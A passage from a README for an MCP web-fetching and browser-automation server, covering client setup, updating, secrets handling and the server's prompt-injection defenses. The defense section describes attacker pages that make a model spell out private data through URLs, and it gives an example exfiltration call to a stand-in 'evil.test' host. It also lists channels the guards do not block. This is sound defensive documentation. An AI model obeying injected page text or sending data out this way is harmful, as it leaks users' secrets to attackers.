For OpenCode, the merge script writes the global config and the steering note:

```bash
node scripts/merge-opencode.mjs node /ABSOLUTE/PATH/dist/index.js --print
node scripts/merge-opencode.mjs node /ABSOLUTE/PATH/dist/index.js --write
```

If you only need the server entry, OpenCode's own CLI is enough (it does not add the steering note or the `legacy` protocol hint):

```bash
opencode mcp add e2e-proof-mcp --global -- node /ABSOLUTE/PATH/dist/index.js
```

OpenCode loads the change live; run `/mcps` (or `opencode mcp list`) and check `e2e-proof-mcp` is connected.

Search and publishing belong to the client. Claude Code uses native WebSearch, Codex and OpenCode use their native search when enabled, and Crush uses whatever search it is configured with. This server handles page fetching, not search. Claude's Artifact publishing workflow stays available; other clients can use a connected publishing tool or deliver durable local movie files, as described in [GUI demo videos](#gui-demo-videos). No publishing service is required to record a movie.

Codex enforces a total tool-call timeout, so progress heartbeats do not make a call unbounded. A lower timeout you explicitly configured remains in force; increase `tool_timeout_sec` in this server's config table if long audits or recordings need it. A human login continues on the server if a client call times out: poll `session_status({name})` to recover it. A cut-short recording is inspected with `movie_list({job})`.

For Crush, add this line to `~/.config/crush/crushrc` (`%USERPROFILE%\.config\crush\crushrc` on Windows):

```bash
mcp add e2e-proof-mcp --type stdio --command node --args /ABSOLUTE/PATH/dist/index.js --timeout 300
```

[&#8593; Back to contents](#contents)

### Updating

Run the same one-liner again. It downloads the latest `main`, rebuilds, re-downloads Chromium if the version changed, and re-registers the server. Near the top it prints the version change, like `installed: 0.3.2 -> 0.4.0`, or tells you you're already on that version. Safe to re-run any time.

It won't put an older version over a newer one. To do that on purpose, set `E2E_PROOF_MCP_FORCE=1` for the run (the `--force` flag does the same thing when you run `install.sh` as a file).

```bash
E2E_PROOF_MCP_FORCE=1 bash -c "$(curl -fsSL https://raw.githubusercontent.com/odysseyalive/e2e-proof-mcp/main/install.sh)"
```

On Windows, set the variable first, then run the one-liner. It stays set until you close that PowerShell window.

```powershell
$env:E2E_PROOF_MCP_FORCE = '1'
```

From a clone, pull the latest changes and run `./install.sh` again.

### Which version you have

The installer prints the version in its last lines. After that, `.install.json` in the install folder records the version, the commit it came from, where it was downloaded from, and when.

```bash
cat ~/.local/share/e2e-proof-mcp/.install.json
```

```powershell
Get-Content $env:LOCALAPPDATA\e2e-proof-mcp\.install.json
```

The server answers too. It reports the same version to the client when it connects, and prints it with `--version`.

```bash
node ~/.local/share/e2e-proof-mcp/dist/index.js --version
```

[&#8593; Back to contents](#contents)

## Configuration

The preferred way to read a page behind a login is to capture a session once with `session_login` (the human signs in; no credentials pass through the model) and then fetch with `web_fetch({url, session})` or browse with `session_attach`. No secrets file is needed for that path.

`secrets.env` is no longer a credential source. The `credKeys`/`envFile` auto-login (a stored password typed into a login form by a headless browser) was retired on 2026-11-28; every login is now captured by the human in a headed window. If a `secrets.env` file still exists on disk (`~/.config/e2e-proof-mcp/secrets.env` or `%APPDATA%\e2e-proof-mcp\secrets.env`), delete it yourself: it holds plaintext passwords and nothing reads it for logins any more. The server still parses it defensively for three guards: the outbound-URL secret scan (`scanForSecrets` in `src/exfil.ts`), the proof-loop environment scrub (`src/run-env.ts`), and the `browser_*` result redaction described below (`redactSecretValues` in `src/exfil.ts`). It is never written or deleted automatically. Set `E2E_PROOF_MCP_SECRETS` to override the path.

If a `secrets.env` file is present, `browser_*` results are also redacted in-process: every occurrence of a `secrets.env` value (8 characters or longer) inside a text block returned by upstream is replaced with a fixed label before it reaches the model (`redactSecretValues` in `src/exfil.ts`). The redaction covers text blocks only, not screenshots, not files saved by filename, and not URL-encoded or otherwise transformed forms of the value. `web_fetch` is a custom tool on its own path and is not covered by this scrub, and neither are the `term_*`, `movie_*` and `session_*` tools.

[&#8593; Back to contents](#contents)

## Untrusted content and prompt injection

Every page this server fetches is controlled by somebody else. A page carrying instructions aimed at the model reading it is indirect prompt injection, and no known mitigation fully prevents it. What follows is what this server does about it, and what it doesn't fix.

One piece of the exposure story lives in the install notes rather than here, because it depends on your host. On a Linux host old enough to need the private glibc runtime, Chromium runs with `--no-sandbox`, against a frozen set of AlmaLinux 8.9 libraries that get no security updates. See [Older Linux hosts](#older-linux-hosts-glibc-older-than-228). The same flag goes on for `browser_*` on any host where the sandbox can't start, cPanel jailshell among them. See [Hosts without Chromium's sandbox](#hosts-without-chromiums-sandbox).

The technique is called spotlighting (Hines et al., Microsoft Research, arXiv:2403.14720). This server uses its delimiting mode, which fences untrusted content inside explicit delimiters with a warning in the opening tag. The project's internal name for the control is provenance framing. The paper's other two modes were considered and rejected. Datamarking was dropped for token cost on large documents and because it mangles code blocks and the quoted citation text `web_fetch` exists to produce. Encoding was not implemented.

### What gets marked

`web_fetch` splits its output in two. The server's own fields (`fetchStatus`, `error`, `note`, `appraisalRequested`) sit outside the fence. Page-derived fields (`text`, `citation`, `cms`, `links`, `references`) go inside an `<untrusted-content>` delimiter with the warning in the opening tag. The `error` field stays outside on purpose. Its strings are actionable guidance from the server itself ("capture it with `session_login` first"), and fencing those would tell the model to ignore its own tool's instructions.

The `browser_*` tools get the one-line `UNTRUSTED_NOTICE` appended to any result that carries page content. `browser_take_screenshot` gets a shorter label placed before the image block instead. That label names no URL. The upstream result carries no page URL at that point, and a cached last-navigated value goes stale on any click, redirect, form submit, or `browser_navigate_back`. A confidently wrong provenance claim is worse than an absent one. `browser_close` and `browser_resize` return no page content and are unmarked.

`wall_report`, `wall_rules` and `browser_status` return learned host names and path shapes inside the `<untrusted-content>` fence, not as server-authored text. Those names come from URLs `web_fetch` was asked to read, so a page can steer them. Constant filing instructions, refusal sentences, enumerated states and rung ids sit outside the fence.

### Outbound exfiltration guards

All outbound fetches pass through `guardOutbound` (`src/exfil.ts`), a single chokepoint shared by `web_fetch` and the upstream `browser_*` tool-call path. `browser_navigate` cannot route around what `web_fetch` enforces.

`scanForSecrets` refuses any URL whose path, query, or fragment contains a known secret value from `secrets.env` or captured storageState cookies. It matches raw, URL-encoded, base64, and base64url forms, and reports the key name in the refusal, never the value.

A per-domain velocity cap limits distinct URLs per registrable domain in a rolling window (default 25 per 10 minutes). Alongside it, an alphabet-signature detector fires on 6 or more URLs from one domain that vary only in a short terminal path segment, subdomain label, or query value. Both guards target the "Memory Heist" shape, where an attacker page instructs the model to spell out private data one character at a time through URL paths.

Localhost, RFC1918, `.local`, and `.internal` hosts are exempt from the velocity guards. Debugging local dev servers is the package's primary job, and a guard that throttles localhost would just be switched off.

Escape hatches are environment variables (`E2E_PROOF_MCP_FETCH_LIMIT`, `E2E_PROOF_MCP_DISABLE_EXFIL_GUARD`), never tool arguments. An injected page can talk the model into passing a flag. It cannot reach the operator's shell.

### What this does not fix

None of this is a solution. A single `web_fetch("https://evil.test/?d=<base64>")` defeats every layer here except `scanForSecrets`, and `scanForSecrets` only knows values this package can enumerate. Nothing here changes whether the model chooses to comply with injected text. These guards raise the cost of the naive drip-exfil variant. That's what they do.

**Accepted gaps in the stop guard.** The following channels are not covered by the per-request stop guard on `web_fetch` renders. Each is a measured, accepted gap (documented in `src/stop-guard.ts`).

- A same-site iframe's document on a stopped key is loaded as often as the page asks during that render, never beyond it: `setBlockedURLs` never blocks a navigation.
- A popup's page on a stopped key is loaded, direct or through a redirect, as often as the page asks during that render, never beyond it: the `page.on('popup')` close comes after its first request.
- A dedicated worker's requests to a stopped key, direct or through a redirect, as often as the page asks during that render, never beyond it: the worker target received `Network.enable` and `setBlockedURLs` (both answered ok) and still sent them.
- A service worker's install fetch to a stopped key, as often as the page asks during that render, never beyond it: same as the dedicated worker.
- A keepalive fetch a `pagehide` handler sends as the page is left, as often as the page asks during that render, never beyond it: turning script off first does not stop it, nor did offline emulation.
- URL-spelling misses: patterns match the raw URL and cannot ignore letter case (this Chrome's `urlPatterns` rejects regexp groups). `gateFor` lowercases a key's first segment, drops empty segments and decodes unreserved `%xx`, so the main-frame hop watch stops `/S/x`, `//s/x` and `/%73/x` for a stopped `/s/` key; only a rule glob keeps letter case. A sub-resource so spelled is not blocked: a pattern would need every encoded spelling (2^n per segment). It is sent as often as the page asks during that render, never beyond it.
- A page's WebSocket connection to a stopped key is not blocked: `setBlockedURLs` does not cover the WebSocket handshake, and `routeWebSocket` would put a page-visible mock in the page.
- Chrome's bare TCP preconnects to an origin are not blocked: they carry no path and send no request bytes, so no store key can be matched to them.
- A shared worker's own requests are not blocked. A shared worker is not a child of the page's CDP target, so `setAutoAttach` does not hold it at start; by the time the page session can attach, the worker's first fetch has already been sent.

[&#8593; Back to contents](#contents)

## License

MIT
